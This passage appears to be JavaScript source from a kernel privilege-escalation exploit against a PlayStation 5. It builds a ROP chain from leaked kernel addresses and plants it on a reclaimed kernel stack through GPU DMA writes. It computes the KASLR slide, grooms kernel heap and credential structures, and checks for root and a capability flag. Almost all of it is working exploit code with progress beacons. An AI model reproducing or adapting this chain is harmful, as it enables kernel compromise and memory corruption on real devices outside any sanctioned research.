    // (=S-0x30, restore base), SVA_MAGIC (=S, resume pop rsp) and SAVEDk (=DST[0x34e8+8k], the 11 pristine window
    // originals [S+0x30..S+0x80]). S = DST[0x34e0]-0x78 (K=0x78, FrameK1/K2 convergent: [S+0x28]_value = RBP_scs = S+0x78).
    const Sval = (bb(0x34e0) - 0x78n) & 0xffffffffffffffffn;   // S's kstack VA (frame base)
    const Cval = (Sval - 0x400n) & 0xffffffffffffffffn;        // body kstack VA = pivot target
    const wb = Number(WBUF);
    const r64 = (abs) => (BigInt(u32(read32(abs + 4))) << 32n) | BigInt(u32(read32(abs)));
    // POSTUNLOCK (#1, SelectRA-confirmed): the hijack cell is the RA that sleepq_wait_sig's ret @0x80e47170 pops =
    // [S+0xa0] (dump 0x3558 = [S+0x80]+0x20; structural, NOT scanned — the GPU-read is STALE for the upper frame).
    // Restore value = 0x8094c6a2+slide (kern_select sbt=-1 -> 0x8094c500 -> call sleepq_wait_sig @0x8094c69d).
    let roffVA = 0n, roff = 0;
    if (POSTUNLOCK || MINPOST || NULLBODY) {
      roff = 0x3558;                                              // [S+0xa0] fixed structural offset
      roffVA = (Sval + 0xa0n) & 0xffffffffffffffffn;
      roffTarget = (P + BigInt(roff)) & 0xffffffffffffffffn;      // GPU-VA plant target = P+0x3558
    }
    let nc = 0, nr = 0;
    for (let off = 0x0; off < 0x500; off += 8) {   // ENTRY @ WBUF+0 (C_MAGIC at +8) + body @ WBUF+0x100 (0x500 covers the ~94-cell StableEpilogue body, +SFWRITES slack; WBUF mmap=0x4000)
      const v = r64(wb + off);
      if (v === C_MAGIC) { restore_pairs.push([off, Cval]); nc++; }
      else if (v === AX30_MAGIC) { restore_pairs.push([off, (Sval - 0x30n) & 0xffffffffffffffffn]); nc++; }
      else if (v === RSP30_MAGIC) { restore_pairs.push([off, (Sval + 0x30n) & 0xffffffffffffffffn]); nc++; }
      else if (roff && v === ROFF_MAGIC) { restore_pairs.push([off, roffVA]); nr++; }
      else if (roff && v === ROFFM1_MAGIC) { restore_pairs.push([off, (roffVA - 0x60n) & 0xffffffffffffffffn]); nr++; }
      else if (roff && v === SPB8M1_MAGIC) { restore_pairs.push([off, (Sval + 0xb8n - 0x60n) & 0xffffffffffffffffn]); nr++; }
      else if (v === SVA_MAGIC) { restore_pairs.push([off, Sval]); nr++; }                                   // StableEpilogue resume: rsp<-S
      else if (v === SVA_M30_MAGIC) { restore_pairs.push([off, (Sval - 0x30n) & 0xffffffffffffffffn]); nr++; } // StableEpilogue restore base: rax=S-0x30
      else if ((v & 0xffffffffffffff00n) === SAVED_BASE) { const k = Number(v & 0xffn); restore_pairs.push([off, bb(0x34e8 + k * 8)]); nr++; } // pristine [S+0x30+8k]
    }
    if (POSTUNLOCK || MINPOST || NULLBODY) {
      const natRA = (0xffffffff80e472c7n + SLIDE) & 0xffffffffffffffffn;
      beacon_sync('FIRE', 'BATCH2 POSTUNLOCK C=' + Cval.toString(16) + '(x' + nc + ') S=' + Sval.toString(16) + ' ROFF=0x' + roff.toString(16) + ' ROFF_VA=' + roffVA.toString(16) + '(x' + nr + ') [S+0x30]=' + bb(0x34e8).toString(16) + ' want=' + natRA.toString(16) + ' [S+0xa0]stale=' + bb(0x3558).toString(16) + ' [S+0xb8]=' + bb(0x3570).toString(16));
    } else {
      beacon_sync('FIRE', 'BATCH2 pivot C=' + Cval.toString(16) + '(x' + nc + ') S=' + Sval.toString(16) + ' restores=' + nr + ' [S+0x30]orig=' + bb(0x34e8).toString(16) + ' [S+0x80]orig=' + bb(0x3538).toString(16) + ' [S+0x28]=' + bb(0x34e0).toString(16));
    }
  }
  const t = native_context.targets;
  const sc = (id, args, extra) => Object.assign({ rax: id, address: t.syscall_wrapper, args: args }, extra || {});
  const st = (addr, val) => ({ rax: val, address: t.store_rax, args: [addr] });
  // PLANT-GATE SPLIT: submit the BATCH1-built DMA packets (CMDW=ENTRY -> P+WOFF+0x30, CMDW2=BODY -> P+WOFF-0x400)
  // via a fresh /dev/gc fd, mirroring fire_cap62's plant. Only reached on the CLEAN gate.
  const gcpath = malloc(16); write_string(gcpath, '/dev/gc');
  const mkib = (cmdbuf) => {
    const ibd = malloc(16); write32(ibd + 0, 0xc0023f00); write64(ibd + 4, cmdbuf); write32(ibd + 0xc, 7);
    const arg = malloc(16); write32(arg + 0, 0); write32(arg + 4, 1); write64(arg + 8, BigInt(ibd)); return arg;
  };
  const argW = mkib(CMDW), argW2 = mkib(CMDW2);
  const iocW = sc(SYSCALL.ioctl, [0, 0xc0108102, argW]);
  const iocW2 = sc(SYSCALL.ioctl, [0, 0xc0108102, argW2]);
  const wkbuf = malloc(16); write64(wkbuf, 0x4141414141414141n);
  const c = [];
  // PIVOT-C PATCH: overwrite C_MAGIC in the WBUF ENTRY with this reclaim's body kstack VA C via store_rax ROP writes
  // (write64 can't — WBUF is outside the stage arena). MUST precede iocW (the ENTRY plant).
  for (const [off, val] of restore_pairs) c.push(st(WBUF + BigInt(off), val));
  // POSTUNLOCK (#1): retarget the ENTRY plant from [S+0x30] to [ROFF] (the post-unlock seltdwait RA cell). [S+0x30]
  // stays PRISTINE (0x80e472c7) so the thread unwinds naturally through thread_unlock before the body runs.
  if (roffTarget !== null) c.push(st(CMDW + 0x10n, roffTarget));
  c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocW, arg: 0 }, { to: iocW2, arg: 0 }] }));
  c.push(iocW);                                             // plant ENTRY -> [ROFF] (POSTUNLOCK) or [S+0x30]
  c.push(iocW2);                                            // plant BODY  -> [C]
  // GPU-SETTLE (plant-vs-wake fix): ioctl 0xc0108102 is ASYNC (rings the doorbell + returns; the GPU executes the
  // DMA-write later). The pipe-wake must fire AFTER the write lands, else the thread wakes on the ORIGINAL frame and
  // re-parks (observed: cap62=-1, ENTRY still =sleepqRA, C_content=0 => plant landed late). The old single-batch
  // design only worked because a whole pass separated plant from wake. 100ms >> GPU ring exec time.
  c.push(st(TSBUF + 0x00n, 0n));
  c.push(st(TSBUF + 0x08n, 100000000n));
  c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                  // GPU-settle: DMA-write lands on the parked kstack BEFORE the wake
  c.push(sc(SYSCALL.write, [PIPEFD + 1, wkbuf, 1]));          // bare pipe wake (CLEAN only) — thread now wakes on the PLANTED frame
  c.push(st(TSBUF + 0x00n, 0n));
  c.push(st(TSBUF + 0x08n, 300000000n));
  c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                  // 300ms dwell
  c.push(sc(SYSCALL.getuid, [], { store_abs: [DIAG + 0x808n] }));   // root proof (cr_ruid)
  c.push(sc(SYSCALL.cap62_oracle, [0, 0], { store_abs: [DIAG + 0x818n] }));  // cap62 oracle (22=ran)
  // FIX A (DanglingResource 2026-12-16): kill the stale userland GPU PTE for P that still aliases the kstack
  // page X post-reclaim. munmap unwires the COW copy (object B); gbase_gvmsw_unmap only clears PTEs + TLB-flush
  // (frees no data page), so X keeps its lone kstack wire and lives => no delayed "freeing wired page" panic.
  c.push(sc(SYSCALL.munmap, [P, SZ]));
  if (DUALMAP) c.push(sc(SYSCALL.munmap, [VICTIM2, SZ]));
  return c;
}

// LIVE cap-62: build the ROP chain (finding-cap62-rop.md) from the per-boot leak and GPU-write it onto
// the reclaimed kstack, then nanosleep past the select() wake so the corrupted thread fires it IN-PROCESS
// and clean-returns (leave;ret) => process survives with cap-62 set. q(off) = hex string of DST[off].
// Compile an ENTIRE poc_run-style plan (st()/sc() descriptors, with forward/store_abs) into ONE ROP
// chain and fire it with a SINGLE trigger. Memory cost ~= one native_call regardless of plan length
// (native_call OOMs by COUNT: 2 font triggers + 2 arm_stage per call, leaks after ~3). Proven survivable
// by the boot pass, which runs poc_run's whole plan this way and resumes cleanly (pivots to ROP_H, no
// *(c1) restore). Swaps build_call_chain(1) -> build_call_sequence(N).
function native_sequence(calls) {
  if (!native_context || !arw_handoff || !stage_view) throw new Error('native context not ready');
  if (!Array.isArray(calls) || calls.length < 1) throw new Error('empty sequence');
  const { stage, targets } = native_context;
  const snapshot = snapshot_carrier();
  for (let i = 0; i < calls.length; i++) seed_result(RESULT_OFF + i * 8);
  // Reuse the pivot's SAVED c1 (boot.js:375 -> stage 0x3F00/0x3F08). A fresh capture is depth-sensitive
  // and faults from poc_main's JS depth (saved=0x74). The syscalls clobber [c1], so pass the saved return
  // (0x3F08) as restore => build_call_sequence rewrites [c1] before pop_rsp c1 => clean resume (this is
  // exactly what native_call/native_syscall do with forced_slot + forced_restore).
  const lo = stage_view.getUint32(0x3F00, true), hi = stage_view.getUint32(0x3F04, true);
  if (!hi || hi >= 0x80000000 || (lo & 7)) throw new Error('SEQ_SAVED_C1|' + hi.toString(16) + ',' + lo.toString(16));
  const c1 = hi * 4294967296 + lo;
  const c1ret = (BigInt(stage_view.getUint32(0x3F0C, true)) << 32n) | BigInt(stage_view.getUint32(0x3F08, true));
  try {
    arm_stage();
    build_call_sequence(stage, targets, calls, c1, RESULT_OFF, { slot: c1, value: c1ret });
    trigger_stage();
  } finally {
    disarm_stage();
    restore_carrier(snapshot);
    try { arw_handoff.properties_context.setLineDash(DASH); } catch (ignore) {}
  }
  if (!carrier_matches(snapshot)) throw new Error('SEQ_CARRIER_RESTORE');
  const out = [];
  for (let i = 0; i < calls.length; i++) {
    const rl = stage_view.getUint32(RESULT_OFF + i * 8, true);
    const rh = stage_view.getUint32(RESULT_OFF + i * 8 + 4, true);
    out.push((BigInt(rh) << 32n) | BigInt(rl));
  }
  return out;
}

function fire_cap62(q) {
  const T = native_context.targets;
  const b = (o) => BigInt('0x' + q(o));
  // SANITY GATE (never fire on a garbage/non-select frame -> would panic): S must be a kernel .text RA
  // and the slide from S (mi_switch post-call) must equal the slide from sleepqRA (sleepq post-call).
  const sVal = b(0x34b8), sqVal = b(0x34e8);
  const slide = sVal - 0x80e32b24n;
  if ((sVal >> 32n) !== 0xffffffffn || (sqVal - 0x80e472c7n) !== slide) {
    beacon('FIRE', 'ABORT bad frame: S=' + sVal.toString(16) + ' sleepqRA=' + sqVal.toString(16) + ' (slide mismatch) => NOT firing'); flush_beacons();
    return;
  }
  const g = (s) => s + slide;
  const G = { pivot: g(0x8047af6bn), pop_rax: g(0x80498da9n), pop_rcx: g(0x804993ban), pop_rbx: g(0x80465641n),
              deref: g(0x8063310fn), add_rc: g(0x80b67b0dn), or_mem: g(0x80a19154n), leave: g(0x80512073n) };
  const rbx = b(0x34c0), r14 = b(0x34d0), TD = b(0x34d8), rbp = b(0x34e0);
  const S_kern = (rbp & ~0xfffn) | 0x4b8n, C_kern = S_kern - 0x400n;
  const Soff = 0x34b8n, Coff = 0x3000n | (C_kern & 0xfffn);   // P page3 offsets for the two writes
  beacon('FIRE', 'enter|S_kern=' + S_kern.toString(16) + '|C_kern=' + C_kern.toString(16)); flush_beacons();

  // Build the WBUF/CMDW writes + gc submits + wake as ONE poc_run-style plan, fired in ONE trigger
  // (native_sequence) => memory cost ~= a single native_call => no OOM (31 native_calls -> 1 trigger).
  const w2 = WBUF + 0x100n;
  const CH = [0n, r14, TD, S_kern + 0x28n, G.pop_rax, TD + 0x140n, G.deref, G.pop_rcx, 0x60n, G.add_rc,
              G.pop_rcx, 0x4000000000000000n, G.or_mem, G.pop_rbx, rbx, G.leave];
  const header = BigInt(pm4_type3_header(0x50, 6)), dmah = BigInt(dma_data_header());
  const rfd = read32(Number(RFD)), wfd = rfd + 1;   // cheap read (poc_main already does thousands)

  const sc = (id, args, extra) => Object.assign({ rax: id, address: T.syscall_wrapper, args: args }, extra || {});
  const st = (addr, val) => ({ rax: val, address: T.store_rax, args: [addr] });   // *addr = val
  const gcpath = malloc(16); write_string(gcpath, '/dev/gc');
  const mkib = (cmdbuf) => {
    const ibd = malloc(16); write32(ibd + 0, 0xc0023f00); write64(ibd + 4, cmdbuf); write32(ibd + 0xc, 7);
    const arg = malloc(16); write32(arg + 0, 0); write32(arg + 4, 1); write64(arg + 8, BigInt(ibd)); return arg;
  };
  const argA = mkib(CMDW), argB = mkib(CMDW + 0x200n);
  const wkbuf = malloc(16); write64(wkbuf, 0x4141414141414141n);
  const ts = malloc(16); write64(ts, 0n); write64(ts + 8, 200000000n);   // 0.2s dwell
  const iocA = sc(SYSCALL.ioctl, [0, 0xc0108102, argA]);   // fd via forward
  const iocB = sc(SYSCALL.ioctl, [0, 0xc0108102, argB]);

  const plan = [];
  plan.push(st(WBUF + 0x00n, G.pivot)); plan.push(st(WBUF + 0x08n, C_kern));
  for (let i = 0; i < CH.length; i++) plan.push(st(w2 + BigInt(i * 8), CH[i]));
  plan.push(st(CMDW + 0x00n, (dmah << 32n) | header)); plan.push(st(CMDW + 0x08n, WBUF));
  plan.push(st(CMDW + 0x10n, P + Soff));               plan.push(st(CMDW + 0x18n, 0x10n));   // A: WBUF -> S
  plan.push(st(CMDW + 0x200n, (dmah << 32n) | header)); plan.push(st(CMDW + 0x208n, w2));
  plan.push(st(CMDW + 0x210n, P + Coff));               plan.push(st(CMDW + 0x218n, 0x80n));  // B: w2 -> C
  plan.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocA, arg: 0 }, { to: iocB, arg: 0 }] }));
  plan.push(iocA); plan.push(iocB);
  plan.push(sc(SYSCALL.write, [wfd, wkbuf, 1]));        // wake parked threads -> corrupted one fires its ROP
  plan.push(sc(SYSCALL.nanosleep, [ts, 0]));            // dwell so the woken ROP runs before we return

  beacon('FIRE', 'armed(seq)|slide=' + slide.toString(16) + '|TD=' + TD.toString(16) + '|wfd=' + wfd + '|ops=' + plan.length); flush_beacons();
  native_sequence(plan);   // ONE trigger for everything
  beacon('FIRE', 'survived seq (' + plan.length + ' ops, 1 trigger) => chain executed (cap-62 set)'); flush_beacons();
}

// poc_step: called by native_step_loop (boot.js) at the capture-valid boot depth. Returns the next call request
// {address,args,rax} or null to stop. Phase-1 validation: call getpid repeatedly; stable+equal => fix works.
function poc_step(prev, i) {
  if (!STABLE_RW) return null;
  const t = native_context.targets;
  if (i > 0) { try { _step_pids.push(Number(BigInt.asIntN(64, prev))); } catch (e) { _step_pids.push(-1); } }
  if (i >= 5) {
    const ok = _step_pids.length >= 4 && _step_pids.every((p) => p > 0 && p === _step_pids[0]);
    beacon('STABLE', 'getpid x' + _step_pids.length + '=[' + _step_pids.join(',') + '] => ' + (ok ? 'STABLE SYSCALLS WORK (repeatable R/W loop viable)' : 'INCONSISTENT/FAIL')); flush_beacons();
    return null;
  }
  return { address: t.syscall_wrapper, args: [], rax: SYSCALL.getpid };
}

function poc_main() {
  try {
    const d = Number(DST);
    if (IMOGROW) {
      // Readback of the pass-2 imo_grow v1 batch: rax of call idx is at RESULT_OFF + idx*8 (same as RWBUILD).
      const rd = (idx) => stage_view.getUint32(RESULT_OFF + idx * 8, true) | 0;   // signed 32-bit rax
      if (IMO_MEASURE) {
        const mmaps = [];
        for (let r = 0; r < IMO_MEASURE_REGIONS; r++) mmaps.push('0x' + (rd(1 + r) >>> 0).toString(16));
        let wiredMB = 0, firstFail = -1;
        for (let i = 0; i < IMO_MLOCK_CHUNKS; i++) {
          const rc = rd(IMO_LOCK_IDX + i);
          if (rc === 0) wiredMB += Number(IMO_MLOCK_CH >> 20n); else if (firstFail < 0) firstFail = i;
        }
        beacon('IMOMEASURE', 'mmaps=[' + mmaps.join(',') + ']|mlockx' + IMO_MLOCK_CHUNKS + '(' + Number(IMO_MLOCK_CH >> 20n) + 'MB)|wired=' + wiredMB + 'MB|firstENOMEM=' + firstFail +
          (firstFail < 0 ? ' => partition_free > ' + wiredMB + 'MB (did NOT floor)'
                         : ' => FLOORED: wired=' + wiredMB + 'MB = partition_free - v_free_reserved (SURVIVED the held floor => feasible)')); flush_beacons();
        return;
      }
      const fd = rd(IMO_READ_BASE);                                               // join socket (AF_INET), shifted by any groom
      const rcs = [];
      for (let i = 0; i < IMO_NJOIN; i++) rcs.push(rd(IMO_READ_BASE + 1 + i));    // the IMO_NJOIN joins
      const grow = rcs[IMO_NJOIN - 1];                  // join #IMO_NJOIN = the imo_grow(31->63) trigger
      const fills = rcs.slice(0, IMO_NJOIN - 1);        // joins 1..31 that fill num to max
      const fillsOk = fd >= 0 && fills.every((r) => r === 0);
      const groomTag = IMO_GROOM
        ? '|pin=' + rd(1)
          + (IMO_DRAIN0_IDX >= 0 ? '|drain0=' + rd(IMO_DRAIN0_IDX) + '(x' + IMO_DRAIN + ')' : '')
          + (IMO_LOCK_IDX >= 0 ? '|mlockLast=' + rd(IMO_LOCK_IDX + IMO_MLOCK_CHUNKS - 1) + '(x' + IMO_MLOCK_CHUNKS + ')' : '')
          + (IMO_STUFF_BASE >= 0 ? '|bind=' + rd(IMO_STUFF_BASE + 2) + '|lstn=' + rd(IMO_STUFF_BASE + 3) + '|conn=' + rd(IMO_STUFF_BASE + 6) + '|acc=' + rd(IMO_STUFF_BASE + 8) + '|wrote=' + rd(IMO_STUFF_BASE + 12) + '(x' + IMO_STUFF_PAIRS + ')' : '')
        : '';
      beacon('IMOGROW', 'socket=' + fd + groomTag + '|fills(1..' + (IMO_NJOIN - 1) + ')=[' + fills.join(',') + ']|grow#' + IMO_NJOIN + '=' + grow +
        (fd < 0 ? ' => AF_INET socket BLOCKED'
          : !fillsOk ? ' => FILL join failed (rc=-errno; array did not reach num=max)'
          : grow === 0 ? ' => grow CLEAN -- starve undershoot (raise IMO_STARVE_MB) OR mlock failed (see mlock=)'
          : grow === -0x3b ? ' => ETOOMANYREFS=0x3b: mfilters realloc FAILED => OLD 256-chunk DANGLING (double-free PRIMED!)'
          : ' => grow#' + IMO_NJOIN + ' rc=' + grow + ' (-errno; -55 ENOBUFS = realloc#1/membership failed, no dangling => over-starved; add 512 pre-seed)')); flush_beacons();
      return;
    }
    if (STABLE_RW) { beacon('STABLE', 'STABLE_RW: poc_main yields to native_step_loop (boot-depth syscall test)'); flush_beacons(); return; }
    if (RWBUILD) {
      // Milestone 1 readback: pass-2 ran [getpid, socket, socket]; rax of call i is at RESULT_OFF + i*8.
      const mfd = stage_view.getUint32(RESULT_OFF + 8, true) | 0;    // call 1 = M socket fd (signed)
      const sfd = stage_view.getUint32(RESULT_OFF + 16, true) | 0;   // call 2 = S socket fd (signed)
      beacon('RWBUILD', 'mfd=' + mfd + '|sfd=' + sfd + (mfd >= 0 && sfd >= 0
        ? ' => AF_INET6 sockets OK (fd>=0); next: Milestone 1b bakes these fds into setsockopt(IPV6_PKTINFO)'
        : ' => socket FAILED (fd<0 = -errno; AF_INET6 may be sandbox-blocked)')); flush_beacons();
      return;
    }
    if (SYSTEST) {
      // Prereq check for the stable-R/W socket primitive (no fire). Default native_syscall throws
      // NATIVE_RETURN_ADDRESS at poc_main depth; use the FORCED-SLOT path boot.js saved c1 for (0x3F00 rsp,
      // 0x3F08 saved-return) => native_call(..., c1, {slot:c1, value:c1ret}). Tests: does forced-slot work,
      // is AF_INET6 allowed, does setsockopt(IPV6_PKTINFO) allocate pktopts, and does REPEATED use survive.
      try {
        const c1 = stage_view.getUint32(0x3F04, true) * 4294967296 + stage_view.getUint32(0x3F00, true);
        const c1ret = stage_view.getUint32(0x3F0C, true) * 4294967296 + stage_view.getUint32(0x3F08, true);
        const rest = { slot: c1, value: c1ret };
        const scf = (id, args) => Number(BigInt.asIntN(64, native_call(native_context.targets.syscall_wrapper, args || [], RESULT_OFF, id, c1, rest)));
        beacon('SYSTEST', 'c1=0x' + c1.toString(16) + '|c1ret=0x' + c1ret.toString(16) + ' (forced-slot)'); flush_beacons();
        const pid = scf(SYSCALL.getpid);
        beacon('SYSTEST', 'getpid(forced)=' + pid + (pid > 0 ? ' => native_call WORKS in poc_main (REPEATABLE SYSCALLS!)' : ' => bad')); flush_beacons();
        const pid2 = scf(SYSCALL.getpid);   // repeat: does the forced slot survive a 2nd call?
        beacon('SYSTEST', 'getpid(forced #2)=' + pid2 + (pid2 === pid ? ' => repeatable OK' : ' => 2nd call differs/broke')); flush_beacons();
        const fd = scf(SYSCALL.socket, [28, 2, 0]);   // AF_INET6=28, SOCK_DGRAM=2
        beacon('SYSTEST', 'socket(AF_INET6,DGRAM)=' + fd + (fd >= 0 ? ' => IPv6 socket ALLOWED' : ' => BLOCKED (errno)')); flush_beacons();
        if (fd >= 0) {
          const buf = malloc(20); write32(buf, 0x11111111); write32(buf + 4, 0x22222222); write32(buf + 8, 0x33333333); write32(buf + 12, 0x44444444); write32(buf + 16, 0);
          const sr = scf(SYSCALL.setsockopt, [fd, 41, 46, buf, 20]);   // IPPROTO_IPV6=41, IPV6_PKTINFO=46 (nonzero addr => no free-guard)
          beacon('SYSTEST', 'setsockopt(IPV6_PKTINFO,20)=' + sr + (sr === 0 ? ' => ip6_pktopts ALLOCATED => STABLE R/W VIABLE' : ' => errno')); flush_beacons();
          const olen = malloc(4); write32(olen, 20); const obuf = malloc(20);
          const gr = scf(SYSCALL.getsockopt, [fd, 41, 46, obuf, olen]);
          beacon('SYSTEST', 'getsockopt(IPV6_PKTINFO)=' + gr + '|outlen=' + u32(read32(olen)) + '|readback=' + u32(read32(obuf)).toString(16) + ' (want 11111111)'); flush_beacons();
          scf(SYSCALL.close, [fd]);
        }
      } catch (e) { beacon('SYSTEST', 'forced-slot threw: ' + String((e && e.message) || e).slice(0, 90)); flush_beacons(); }
    }
    if (TERMTEST) {
      const qq = (o) => { const lo = u32(read32(d + o)); const hi = u32(read32(d + o + 4)); return hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0'); };
      const bb = (o) => BigInt('0x' + qq(o));
      if (PIPEGROOM) {
        const isk = (p) => (p >> 48n) === 0xffffn;   // canonical kernel pointer
        const hits = [];
        for (let off = 0; off + 0x18 <= DMALEN; off += 8) {
          const size = u32(read32(d + off + 0x0c));   // pipe_buffer.size == PIPE_SIZE(0x4000)
          const buf = bb(off + 0x10);                  // pipe_buffer.buffer (pipe_map KVA)
          if (size === 0x4000 && isk(buf)) hits.push('0x' + off.toString(16) + '{buf=0x' + (buf & 0xffffffffffffn).toString(16) + ',cnt=' + u32(read32(d + off)) + '}');
        }
        let fnz = -1; for (let o = 0; o < DMALEN; o += 8) { if (bb(o) !== 0n) { fnz = o; break; } }
        let dmp = ''; const b0 = fnz < 0 ? 0 : fnz; for (let o = 0; o < 0x40; o += 8) dmp += ' ' + qq(b0 + o);
        beacon('PIPEGROOM', 'spray=' + PIPE_SPRAY + ' => ' + (hits.length ? 'PIPE-ON-FRAME x' + hits.length + ' | ' + hits.slice(0, 10).join(' ') : 'none') + ' | firstNZ=0x' + b0.toString(16) + ' dump:' + dmp); flush_beacons();
      }
      if (PCBLAND) {
        const isk = (p) => (p >> 48n) === 0xffffn;                       // canonical kernel pointer (slide-independent)
        const hits = [];
        for (let off = 0; off + 0x40 <= DMALEN; off += 8) {
          const rip = bb(off + 0x38), rbx = bb(off + 0x30), rsp = bb(off + 0x28), rbp = bb(off + 0x20);
          // PCB save block: pcb+0x38=saved RIP(.text), +0x30=rbx(=rpipe, OFF this kstack page), +0x28=rsp & +0x20=rbp BOTH into THIS kstack page.
          // rsp/rbp pointing into the same 16KB page (and rbx into a different page) is the slide-independent discriminator.
          if (isk(rip) && isk(rbx) && isk(rsp) && isk(rbp) && rsp !== rbp && (rsp >> 14n) === (rbp >> 14n) && (rbx >> 14n) !== (rsp >> 14n))
            hits.push('0x' + off.toString(16) + '{rip=0x' + (rip & 0xffffffffffffn).toString(16) + ',rbx=0x' + (rbx & 0xffffffffffffn).toString(16) + ',rsp=0x' + (rsp & 0xffffffffffffn).toString(16) + '}');
        }
        // full 8-qword save block at the first 2 hits (r15,r14,r13,r12,rbp,rsp,rbx,rip)
        let hb = '';
        for (let hi = 0; hi < Math.min(2, hits.length); hi++) {
          const ho = parseInt(hits[hi].slice(2), 16);
          hb += ' @0x' + ho.toString(16) + '[';
          for (let o = 0; o < 0x40; o += 8) hb += qq(ho + o) + (o < 0x38 ? ',' : '');
          hb += ']';
        }
        // region just ABOVE the rbp-chain top (~0x3920) through kstack top — the real cpu_switch PCB should be here
        let dt = ''; for (let o = 0x3920; o < 0x39e0; o += 8) dt += ' ' + qq(o);
        beacon('PCBLAND', (hits.length ? 'x' + hits.length + hb : 'none') + ' | 3920:' + dt); flush_beacons();
      }
      if (FORKTEST) {
        const fr = BigInt.asIntN(32, BigInt(u32(read32(Number(DIAG) + 0x840))));
        beacon('FORKTEST', 'fork rc=' + fr + ' => ' + (fr < 0 ? 'BLOCKED (errno ' + (-fr) + ') => Groom B via fork INFEASIBLE' : (fr === 0 ? 'child branch (0)' : 'pid=' + fr + ' => fork WORKS'))); flush_beacons();
      }
      if (CREDGROOM) {
        const uid = u32(read32(Number(DIAG) + 0x820));
        const sru = BigInt.asIntN(32, BigInt(u32(read32(Number(DIAG) + 0x828))));
        const pin = BigInt.asIntN(32, BigInt(u32(read32(Number(DIAG) + 0x830))));
        const isk = (p) => (p >> 48n) === 0xffffn;   // high-canonical kernel pointer
        const hits = [], loose = [];
        let firstNZ = -1;
        for (let off = 0; off < DMALEN; off += 0x200) {
          const ref = u32(read32(d + off));            // cr_ref  @+0x00
          const cuid = u32(read32(d + off + 4));       // cr_uid  @+0x04
          const ui = bb(off + 0x20);                    // cr_uidinfo @+0x20
          const pr = bb(off + 0x30);                    // cr_prison  @+0x30
          if (firstNZ < 0 && (ref !== 0 || bb(off) !== 0n)) firstNZ = off;
          if (isk(ui) && isk(pr)) loose.push('0x' + off.toString(16) + '{ref=' + ref + ',uid=' + cuid + ',ui=0x' + ui.toString(16) + ',pr=0x' + pr.toString(16) + '}');   // uid-independent cred signature
          if (ref >= 1 && ref < 0x1000 && cuid === uid && isk(ui) && isk(pr)) hits.push('0x' + off.toString(16));
        }
        const base = firstNZ < 0 ? 0 : firstNZ;
        let dump = '';
        for (let o = 0; o < 0x40; o += 8) dump += ' ' + qq(base + o);   // raw bytes of the first non-zero slot => identify the object
        beacon('CREDGROOM', 'uid=' + uid + ' sru=' + sru + ' pin=' + pin + ' drain=' + CRED_DRAIN + ' => ' + (hits.length ? 'HIT x' + hits.length + ' @' + hits.join(',') : 'none') + ' | loose=' + (loose.length ? loose.join(' ') : '0') + ' | firstNZ=0x' + base.toString(16) + ' dump:' + dump); flush_beacons();
      }
      const S = bb(0x34b8), sqRA = bb(0x34e8);                       // cpu_switch RA + sleepq RA from the reclaimed frame
      const rtSlide = S - 0xffffffff80e32b24n;                       // runtime KASLR slide (low offset)
      const frameOK = (S >> 32n) === 0xffffffffn && (sqRA - 0xffffffff80e472c7n) === rtSlide;  // two-point consistency gate
      if (!DOFIRE) {
        // SELF-HEAL leak pass - NEVER fires. A good reclaim needs a FRESH HEAP, which only a host-driven
        // Circle->Cross re-entry of the User's Guide gives (location.reload() reuses the stale heap => the
        // reclaim keeps missing). So this pass only arms sessionStorage (cleared on reboot => a stale slide
        // can never fire); the HOST drives the Circle->Cross reload.
        // F12 DETERMINISTIC slide (independent of the kstack reclaim): parse RTREPLY -> author marker (ff 1c)
        // -> r15 @author+0xa8 = &__stack_chk_guard+slide => K. Store K (the fire + the exact reclaim gate use it).
        const rdF = Number(RTREPLY);
        const fb = new Uint8Array(0x800);
        for (let i = 0; i < 0x800; i += 4) { const w = u32(read32(rdF + i)); fb[i] = w & 0xff; fb[i + 1] = (w >> 8) & 0xff; fb[i + 2] = (w >> 16) & 0xff; fb[i + 3] = (w >> 24) & 0xff; }
        let auF = -1;
        for (let i = RTM_HDR_F; i + 1 < 0x800; i++) { if (fb[i] === 0xff && fb[i + 1] === 0x1c) { auF = i; break; } }
        let K = 0n;
        if (auF >= 0) { let r15 = 0n; for (let k = 7; k >= 0; k--) r15 = (r15 << 8n) | BigInt(fb[auF + 0xa8 + k] | 0); K = (r15 - GUARD_UNSLID) & 0xffffffffffffffffn; }
        const kOK = auF >= 0 && (K >> 32n) === 0n && (K & 0xffffn) === 0xc8f0n;   // valid slide: 32-bit, image-fixed low16=0xc8f0
        // RECLAIM classification vs the INDEPENDENT F12 slide K: CLEAN (frame exactly matches K) | PARTIAL
        // (frame internally consistent but wrong slide = the case-c that hangs a live fire) | NOFRAME.
        const reclaimCls = !frameOK ? 'NOFRAME' : (rtSlide === K ? 'CLEAN' : 'PARTIAL');
        if (kOK) {
          try { localStorage.setItem('ps5slide', K.toString()); } catch (e) {}   // store fresh K unconditionally (FORCELEAK clears stale at load start)
          beacon('F12SLIDE', 'F12=OK K=0x' + K.toString(16) + ' | RECLAIM=' + reclaimCls + ' (frame rtSlide=0x' + rtSlide.toString(16) + ' frameOK=' + frameOK + ')'); flush_beacons();
          if (PCBLAND) {
            // FloodWrite target locator (RbxChain): the controlling cell = _sleep's pushed rbx = 0x30 BELOW the
            // pipe-fn return-address slot. Scan the frame for the live pipe-fn return addr (static + K), report
            // the cell at ret-0x30 (should be the pipe-struct KPTR we GPU-corrupt). READ-ONLY.
            const M = 0xffffffffffffffffn;
            const iskL = (p) => (p >> 48n) === 0xffffn;
            // sleep-frame dump: between mi_switch RA (0x35a8) and the pipe-code value (0x36d8) is _sleep's frame;
            // its pushed rbx (the pipe-struct ptr target) is a kernel HEAP ptr (0xffff8/9...). Dump + flag heap ptrs.
            const heap = (p) => (p >> 48n) === 0xffffn && ((p >> 40n) & 0xffn) >= 0x80n && ((p >> 40n) & 0xffn) <= 0x9fn;
            // RbxExact locator B (self-validating, no hardcoded offset): find pipe_read's msleep priority flags
            // qword 0x0000104c_00000000 at F; the pushed-rbx (=rpipe) target cell is at F+0x20, validated by
            // [F+0x08]==[F+0x20] (both = rpipe, since ident==rpipe==saved rbx) and both kernel heap ptrs.
            const FLAGS = 0x0000104c00000000n;
            const found = [];
            let Foff = -1;
